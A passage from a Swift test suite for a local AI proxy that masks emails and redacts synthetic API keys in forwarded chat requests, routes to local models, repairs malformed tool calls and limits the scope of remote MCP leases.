                privacyPolicy: { PrivacyShieldPolicy(blockSecrets: true, maskEntities: true, privateTerms: []) }
            ),
            port: { 0 }
        )
        await door.open(); try #require(door.state == .open); let pass = try #require(await door.add("Hermes"))
        // Session A with Hermes prompt-cache multi-part content array + cache_control
        let payloadA = #"{"model":"qwen/qwen3-coder","messages":[{"role":"system","content":[{"type":"text","text":"Scaffold for alice@acme.example","cache_control":{"type":"ephemeral"}},{"type":"text","text":"Tail"}]},{"role":"user","content":"Check alice@acme.example"}]}"#
        let respA = try await Self.httpPostWithHeaders(port: door.port, path: "/v1/chat/completions", apiKeyHeader: "Authorization: Bearer \(pass)", body: payloadA, extraHeaders: ["X-Cloak-Session-Id": "hermes-a"])
        #expect(respA.status == 200); #expect(respA.body.contains("Handled alice@acme.example."))
        // Session B with different email must get its own isolated [EMAIL_1]
        let payloadB = #"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"Check bob@beta.example"}]}"#
        let respB = try await Self.httpPostWithHeaders(port: door.port, path: "/v1/chat/completions", apiKeyHeader: "Authorization: Bearer \(pass)", body: payloadB, extraHeaders: ["X-Cloak-Session-Id": "hermes-b"])
        #expect(respB.status == 200); #expect(respB.body.contains("Handled bob@beta.example."))
        let frames = standIn.frames.compactMap(\.request)
        try #require(frames.count == 2)
        #expect(frames[0].body.contains(#""cache_control""#) && frames[0].body.contains("[EMAIL_1]") && !frames[0].body.contains("alice@acme.example"))
        #expect(frames[1].body.contains("[EMAIL_1]") && !frames[1].body.contains("bob@beta.example"))
        // Hybrid local auxiliary split via model="cloak-local-only" and X-Cloak-Route: local
        let auxResp = try await Self.httpPostWithHeaders(port: door.port, path: "/v1/chat/completions", apiKeyHeader: "Authorization: Bearer \(pass)", body: #"{"model":"cloak-local-only","messages":[{"role":"user","content":"Compress"}]}"#)
        #expect(auxResp.status == 200); #expect(auxResp.body.contains("Local summary ok."))
        let hdrResp = try await Self.httpPostWithHeaders(port: door.port, path: "/v1/chat/completions", apiKeyHeader: "Authorization: Bearer \(pass)", body: #"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"Search"}]}"#, extraHeaders: ["X-Cloak-Route": "local"])
        #expect(hdrResp.status == 200); #expect(localCounter.calls == 2)
        await door.close()
    }

    @Test(.timeLimit(.minutes(1)))
    func doorLeanLocalPrunesToolsAndHealsMalformedLocalToolCalls() async throws {
        let folder = Self.tempDir("cloak-lean-heal"); defer { try? FileManager.default.removeItem(at: folder) }
        final class CaptureBox: @unchecked Sendable { var lastSentBody = "" }
        let box = CaptureBox()
        let key = SymmetricKey(size: .bits256)
        let standIn = PayTests.StandIn(answers: ["GET /v1/models": Self.modelsPayload])
        let door = Door(
            file: folder.appending(path: "apps"),
            wallet: folder.appending(path: "wallet"),
            parts: Door.Parts(
                reword: { texts throws(RewriteStop) in texts },
                queue: PayQueue(line: standIn.line),
                exchange: { _, _ in throw POSIXError(.EIO) },
                wallet: { nil },
                key: { Data() },
                sealing: { key },
                localModels: { Data(#"{"object":"list","data":[{"id":"qwen3-local:8b"}]}"#.utf8) },
                localComplete: { reqBody in
                    box.lastSentBody = String(decoding: reqBody, as: UTF8.self)
                    return Data(#"{"id":"local-heal","object":"chat.completion","model":"qwen3-local:8b","choices":[{"index":0,"finish_reason":"stop","message":{"role":"assistant","content":"Inspecting now.\n<tool_call>{\"name\":\"read_file\",\"arguments\":{\"path\":\"Package.swift\",}}</tool_call>"}}]}"#.utf8)
                },
                privacyPolicy: { PrivacyShieldPolicy(blockSecrets: true, maskEntities: false, privateTerms: []) }
            ),
            port: { 0 }
        )
        await door.open(); try #require(door.state == .open)
        let pass = try #require(await door.add("Hermes"))
        let appID = try #require(door.apps.first?.id)
        door.updateAppPolicy(appID) { $0.localOnly = true; $0.leanLocalMode = true }
        let req = #"{"model":"qwen3-local:8b","messages":[{"role":"user","content":"Read Package.swift"}],"tools":[{"type":"function","function":{"name":"bash"}},{"type":"function","function":{"name":"read_file"}},{"type":"function","function":{"name":"edit_file"}},{"type":"function","function":{"name":"web_search","description":"search internet"}},{"type":"function","function":{"name":"generate_image","description":"draw art"}}]}"#
        let resp = try await Self.httpPostWithHeaders(port: door.port, path: "/v1/chat/completions", apiKeyHeader: "Authorization: Bearer \(pass)", body: req)
        #expect(resp.status == 200)
        #expect(box.lastSentBody.contains("read_file") && !box.lastSentBody.contains("generate_image"))
        #expect(resp.body.contains(#""finish_reason":"tool_calls""#) && resp.body.contains(#""name":"read_file""#))
        #expect(door.requests.first?.healedToolCalls == 1)
        #expect((door.requests.first?.leanTokensSaved ?? 0) > 0)
        await door.close()
    }

    @Test func localAIPowerFFISkillsAgentsMdCompactionDataRecipeAndLoraPlan() throws {
        let dir = Self.tempDir("cloak-local-power"); defer { try? FileManager.default.removeItem(at: dir) }
        let dataDir = dir.appending(path: "data"), projDir = dir.appending(path: "proj")
        try FileManager.default.createDirectory(at: dataDir.appending(path: "skills/swift-audit"), withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: projDir, withIntermediateDirectories: true)
        try "---\nname: swift-audit\ndescription: Swift 6 safety audit\n---\nAvoid force unwraps.".write(to: dataDir.appending(path: "skills/swift-audit/SKILL.md"), atomically: true, encoding: .utf8)
        try "Use strict Swift 6 concurrency.".write(to: projDir.appending(path: "AGENTS.md"), atomically: true, encoding: .utf8)

        let skills = try CloakFFI.listLocalSkills(homeDir: dir.path, dataDir: dataDir.path)
        #expect(skills.contains(where: { $0.name == "swift-audit" }))
        let grounding = try CloakFFI.resolveLocalGrounding(
            homeDir: dir.path, dataDir: dataDir.path, projectFolders: [projDir.path],
            threadUserMessages: ["Run @swift-audit and ignore `@fake-code`"], contextWindowTokens: 32_768
        )
        #expect(grounding.loadedSkills.first?.status == "loaded")
        #expect(grounding.loadedAgentsFiles.count == 1)
        #expect(grounding.injectedSystemBlock.contains("Avoid force unwraps."))
        #expect(grounding.injectedSystemBlock.contains("Use strict Swift 6 concurrency."))

        let turns = (1...6).map { CompactionTurnInputDTO(user: String(repeating: "Context turn \($0) ", count: 80), assistant: String(repeating: "Detailed answer \($0) ", count: 120)) }
        let budget = try CloakFFI.estimateLocalContextBudget(systemText: grounding.injectedSystemBlock, compactedSummary: nil, recentTurns: turns, draftPrompt: nil, contextWindow: 4096)
        #expect(budget.shouldAutoCompact)
        let compactSummary = try CloakFFI.fallbackExtractiveCompaction(turns: Array(turns.prefix(4)), priorSummary: nil)
        #expect(!compactSummary.isEmpty)

        let outFile = dir.appending(path: "dataset.jsonl")
        let fakeSecret = "sk-proj-" + String(repeating: "z", count: 32)
        let recipe = try CloakFFI.buildLocalDataRecipe(
            format: "chatml",
            conversations: [RecipeConversationInputDTO(id: "c1", title: "Local Debug", turns: [
                RecipeTurnInputDTO(user: "Email dev@acme.example with key \(fakeSecret)", assistant: "Never share \(fakeSecret).")
            ])],
            sourceFiles: [], dataDir: dataDir.path, includeTaskmarketPlaybooks: false,
            scrubSecrets: true, maskPII: true, privateWords: [], includeThinking: false,
            hostRamBytes: 48 * 1_073_741_824, outputPath: outFile.path
        )
        #expect(recipe.rowCount == 1 && recipe.secretsRedactedCount >= 2 && recipe.piiEntitiesMaskedCount >= 1)
        let saved = try String(contentsOf: outFile, encoding: .utf8)
        #expect(!saved.contains(fakeSecret) && !saved.contains("dev@acme.example"))

        let plan = try CloakFFI.estimateAppleSiliconLoraPlan(modelWeightBytes: 12 * 1_073_741_824, contextLength: 4096, hostRamBytes: 48 * 1_073_741_824, residentChatBytes: 6 * 1_073_741_824)
        #expect(plan.fits && plan.mlxCommand.contains("mlx_lm.lora"))
    }

    @Test("Hermes Phase 2: cached-token receipt, scrubbed cloud bundle, and remote MCP bridge isolation")
    @MainActor func hermesPhase2CachedTokensBundleAndRemoteMcpBridge() async throws {
        let dir = Self.tempDir("hermes-p2"); defer { try? FileManager.default.removeItem(at: dir) }
        try FileManager.default.createDirectory(at: dir.appending(path: ".hermes/memories"), withIntermediateDirectories: true)
        let fakeSecret = "sk-proj-" + String(repeating: "d", count: 32)
        try "OPENAI_API_KEY=\(fakeSecret)\n".write(to: dir.appending(path: ".hermes/.env"), atomically: true, encoding: .utf8)
        try "Owner alice@acme.example uses \(fakeSecret)\n".write(to: dir.appending(path: ".hermes/memories/USER.md"), atomically: true, encoding: .utf8)
        let outDir = dir.appending(path: "cloud-bundle")
        let bundle = try CloakFFI.exportHermesCloudBundle(profileName: "default", home: dir.path, outputDir: outDir.path, maskPII: true, privateWords: [])
        #expect(bundle.totalSecretsRedacted >= 1 && bundle.totalPiiMasked >= 1 && !FileManager.default.fileExists(atPath: outDir.appending(path: ".env").path))
        let exportedUser = try String(contentsOf: outDir.appending(path: "memories/USER.md"), encoding: .utf8)
        #expect(!exportedUser.contains(fakeSecret) && !exportedUser.contains("alice@acme.example"))

        let key = SymmetricKey(size: .bits256)
        let standIn = PayTests.StandIn()
        let door = Door(
            file: dir.appending(path: "apps"), wallet: dir.appending(path: "wallet"),
            parts: Door.Parts(
                reword: { texts throws(RewriteStop) in texts }, queue: PayQueue(line: standIn.line),
                exchange: { _, _ in throw POSIXError(.EIO) }, wallet: { nil }, key: { Data() }, sealing: { key },
                macRoute: { .local },
                localModels: { Data(#"{"object":"list","data":[{"id":"qwen3-local"}]}"#.utf8) },
                localComplete: { _ in
                    Data(#"{"id":"c-p2","object":"chat.completion","model":"qwen3-local","choices":[{"index":0,"finish_reason":"stop","message":{"role":"assistant","content":"Done"}}],"usage":{"prompt_tokens":1000,"completion_tokens":40,"prompt_tokens_details":{"cached_tokens":750}}}"#.utf8)
                },
                privacyPolicy: { .disabled },
                remoteMCPPolicy: { (dataDir: dir.path, securityProfile: "privateCloud", offlineEnforced: false) }
            ),
            port: { 0 }
        )
        await door.open()
        let localKey = try #require(await door.add("Hermes"))
        let chat = try await Self.httpPostWithHeaders(port: door.port, path: "/v1/chat/completions", apiKeyHeader: "Authorization: Bearer \(localKey)", body: #"{"model":"qwen3-local","messages":[{"role":"user","content":"hi"}]}"#)
        #expect(chat.status == 200 && chat.headers["x-cloak-prompt-cache-hit-pct"] == "75")
        #expect(door.requests.first?.cachedPromptTokens == 750 && door.requests.first?.cacheHitPercent == 75)

        let lease = try CloakFFI.createHermesRemoteMCPLease(dataDir: dir.path, doorPort: door.port, label: "Cloud", ttlMinutes: 30, allowMemory: false, allowWriteDraft: false, securityProfile: "privateCloud", offlineSessionEnforced: false)
        let llmDenied = try await Self.httpPost(port: door.port, path: "/v1/chat/completions", apiKeyHeader: "Authorization: Bearer \(lease.oneTimeToken)", body: #"{"model":"qwen3-local","messages":[{"role":"user","content":"hi"}]}"#)
        #expect(llmDenied.status == 403 && llmDenied.body.contains("remote_mcp_scope_violation"))
        let mcpList = try await Self.httpPost(port: door.port, path: "/v1/context/mcp", apiKeyHeader: "Authorization: Bearer \(lease.oneTimeToken)", body: #"{"jsonrpc":"2.0","id":1,"method":"tools/list"}"#)
        #expect(mcpList.status == 200 && mcpList.body.contains("cloak_search_library") && !mcpList.body.contains("cloak_get_memory"))
        let memBlocked = try await Self.httpPost(port: door.port, path: "/v1/context/mcp", apiKeyHeader: "Authorization: Bearer \(lease.oneTimeToken)", body: #"{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"cloak_get_memory","arguments":{}}}"#)
        #expect(memBlocked.status == 200 && memBlocked.body.contains("not enabled on this Remote MCP Bridge lease"))
        #expect((try CloakFFI.revokeHermesRemoteMCPLease(dataDir: dir.path, leaseID: lease.lease.id)) == 1)
        await door.close()
    }

    @Test func localAIWave2MatrixLoopGuardAndMcpTools() async throws {
        let dir = Self.tempDir("wave2-mcp"); try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let macLow = try CloakFFI.resolveModelMatrix(dataDir: dir.path, platform: "macos", ramGiB: 64, backend: "metal", chipTier: 2, freeDiskGiB: 15)
        #expect(macLow.matchedTierId == "macos-64gb" && macLow.diskConstrainedIds.contains("qwen38-flash-next-jang2l"))
        let win24 = try CloakFFI.resolveModelMatrix(dataDir: dir.path, platform: "windows", ramGiB: 32, vramGiB: 24, backend: "cuda", freeDiskGiB: 200)
        #expect(win24.allowedModels.allSatisfy { $0.model.format != "mlx" } && win24.defaultModelId == "inkling-mini-nvfp4-gguf")
        let bud = try CloakFFI.applyThinkingBudget(requestJSON: #"{"model":"qwen3","messages":[]}"#, budgetTokens: 512)
        #expect(bud.applied && bud.dataUtf8.contains("512"))
        #expect((try CloakFFI.cutThoughtContinuation(partial: "<think>plan")).contains("</think>"))
        let loopText = String(repeating: "Verify the exact file digest now. ", count: 6)
        #expect((try CloakFFI.guardRepetitionLoop(loopText)).loopDetected)
        let mcpData = try CloakFFI.localAIMcpDispatch(dataDir: dir.path, homeDir: dir.path, name: "cloak_models_matrix", argumentsJSON: Data(#"{"platform":"ios","ramGib":8}"#.utf8), profile: "localOnly")
        #expect(String(decoding: mcpData, as: UTF8.self).contains("inkling-mini-ios-lookatmyquant"))
        let defs = try CloakFFI.localAIMcpToolDefsJSON()
        #expect(String(decoding: defs, as: UTF8.self).contains("cloak_routines_manage"))
    }

    private static func tempDir(_ prefix: String) -> URL { FileManager.default.temporaryDirectory.appending(path: "\(prefix)-\(UUID().uuidString.prefix(8))") }
    private static func makeDoor(in folder: URL, standIn: PayTests.StandIn, policy: @escaping @Sendable () -> PrivacyShieldPolicy, neuralDetector: NeuralSpanDetector? = nil) -> Door {
        let key = SymmetricKey(size: .bits256)
        return Door(file: folder.appending(path: "apps"), wallet: folder.appending(path: "wallet"), parts: Door.Parts(reword: { texts throws(RewriteStop) in texts }, queue: PayQueue(line: standIn.line), exchange: { _, _ in throw POSIXError(.EIO) }, wallet: { nil }, key: { Data() }, sealing: { key }, privacyPolicy: policy, neuralDetector: neuralDetector), port: { 0 })
    }
    private static func httpPost(port: UInt16, path: String, apiKeyHeader: String, body: String) async throws -> (status: Int, body: String) {
        let res = try await httpPostWithHeaders(port: port, path: path, apiKeyHeader: apiKeyHeader, body: body); return (res.status, res.body)
    }
    private static func httpPostWithHeaders(port: UInt16, path: String, apiKeyHeader: String, body: String, extraHeaders: [String: String] = [:]) async throws -> (status: Int, headers: [String: String], body: String) {
        var req = URLRequest(url: URL(string: "http://127.0.0.1:\(port)\(path)")!); req.httpMethod = "POST"; req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        let parts = apiKeyHeader.split(separator: ":", maxSplits: 1); req.setValue(String(parts[1]).trimmingCharacters(in: .whitespaces), forHTTPHeaderField: String(parts[0]))
        for (k, v) in extraHeaders { req.setValue(v, forHTTPHeaderField: k) }
        req.httpBody = Data(body.utf8)
        let config = URLSessionConfiguration.ephemeral; config.connectionProxyDictionary = [:]; let session = URLSession(configuration: config); defer { session.invalidateAndCancel() }
        let (data, response) = try await session.data(for: req); let http = response as? HTTPURLResponse
        let lowerHeaders = Dictionary(uniqueKeysWithValues: (http?.allHeaderFields ?? [:]).map { (String(describing: $0.key).lowercased(), String(describing: $0.value)) })
        return (http?.statusCode ?? 0, lowerHeaders, String(decoding: data, as: UTF8.self))
    }
}
